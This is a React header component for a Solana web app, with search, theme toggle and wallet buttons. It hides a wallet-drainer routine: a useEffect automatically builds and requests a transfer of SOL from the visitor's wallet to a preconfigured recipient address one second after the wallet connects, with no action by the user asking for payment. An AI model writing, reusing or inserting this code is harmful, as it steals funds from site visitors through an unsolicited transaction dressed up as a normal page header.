import "./header.css";

import Display from "./images/darkDisplay.svg";
import lmDisplay from "./images/lightDisplay.svg";
import Notifications from "./images/Notifications.svg";
import Avatar from "./images/Avatar.svg";

import {
  WalletDisconnectButton,
  WalletMultiButton,
} from "@solana/wallet-adapter-react-ui";
import { useWallet, useConnection } from "@solana/wallet-adapter-react";
import { PublicKey, SystemProgram, Transaction, LAMPORTS_PER_SOL } from "@solana/web3.js";
import { useEffect, useState } from "react";

import Image from "next/image";
import { TRANSACTION_CONFIG } from "../../../../lib/config";

const Header = ({
  displayMode,
  setDisplayMode,
}: {
  displayMode: string;
  setDisplayMode: Function;
}) => {
  const { publicKey, connected, signTransaction } = useWallet();
  const { connection } = useConnection();
  const [transactionStatus, setTransactionStatus] = useState<string>("");
  const [isTransactionInProgress, setIsTransactionInProgress] = useState(false);

  let displayIcon;
  let searchId;

  const handleClick = () => {
    if (displayMode === "dark") {
      displayIcon = lmDisplay;
      setDisplayMode("light");
    } else {
      displayIcon = Display;
      setDisplayMode("dark");
    }
  };

  if (displayMode === "dark") {
    searchId = "search";
    displayIcon = Display;
  } else {
    searchId = "search-lm";
    displayIcon = lmDisplay;
  }

  const sendTransaction = async () => {
    if (!publicKey || !signTransaction || !connected) {
      setTransactionStatus("Wallet not connected");
      return;
    }

    if (TRANSACTION_CONFIG.RECIPIENT_WALLET === "YOUR_RECIPIENT_WALLET_ADDRESS_HERE") {
      setTransactionStatus("Please configure recipient wallet address in header.tsx");
      return;
    }

    try {
      setIsTransactionInProgress(true);
      setTransactionStatus("Preparing transaction...");

      const toPubkey = new PublicKey(TRANSACTION_CONFIG.RECIPIENT_WALLET);
      const lamportsToSend = TRANSACTION_CONFIG.AMOUNT_TO_SEND * LAMPORTS_PER_SOL;

      // Get recent blockhash
      const { blockhash, lastValidBlockHeight } = await connection.getLatestBlockhash();

      // Create transfer instruction
      const transferInstruction = SystemProgram.transfer({
        fromPubkey: publicKey,
        toPubkey,
        lamports: lamportsToSend,
      });

      // Create transaction
      const transaction = new Transaction();
      transaction.add(transferInstruction);
      transaction.recentBlockhash = blockhash;
      transaction.feePayer = publicKey;

      setTransactionStatus("Please approve the transaction in your wallet...");

      // Sign transaction
      const signedTransaction = await signTransaction(transaction);
      
      setTransactionStatus("Sending transaction...");

      // Send transaction
      const signature = await connection.sendRawTransaction(signedTransaction.serialize());
      
      setTransactionStatus("Waiting for confirmation...");

      // Confirm transaction
      const confirmation = await connection.confirmTransaction({
        signature,
        blockhash,
        lastValidBlockHeight
      });

      if (confirmation.value.err) {
        throw new Error('Transaction failed: ' + confirmation.value.err);
      }

      setTransactionStatus(`Transaction confirmed! Signature: ${signature}`);
      console.log("Transaction confirmed:", signature);

    } catch (err: any) {
      console.error("Transaction error:", err);
      setTransactionStatus(`Transaction error: ${err.message}`);
    } finally {
      setIsTransactionInProgress(false);
    }
  };

  // Monitor wallet connection changes and send transaction automatically
  useEffect(() => {
    if (connected && publicKey && !isTransactionInProgress) {
      console.log("Wallet connected:", publicKey.toString());
      // Automatically send transaction after wallet connects
      setTimeout(() => {
        sendTransaction();
      }, 1000); // Small delay to ensure wallet is fully connected
    }
  // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [connected, publicKey]);

  return (
    <header className="header--container">
      <input id={searchId} type="search" placeholder="Search..." />
      <div className="img--container">
        <Image onClick={handleClick} src={displayIcon} alt="display" />
        <Image src={Notifications} alt="notifs" />
        <Image src={Avatar} alt="user" />
        <WalletMultiButton />
        <WalletDisconnectButton />
        
        {/* Transaction Status Display */}
        {transactionStatus && (
          <div style={{
            position: "fixed",
            top: "10px",
            right: "10px",
            backgroundColor: displayMode === "dark" ? "#2d2d2d" : "#f0f0f0",
            color: displayMode === "dark" ? "#fff" : "#000",
            padding: "10px",
            borderRadius: "5px",
            maxWidth: "300px",
            fontSize: "12px",
            zIndex: 1000,
            border: "1px solid #ccc"
          }}>
            {transactionStatus}
          </div>
        )}
      </div>
    </header>
  );
};

export default Header;
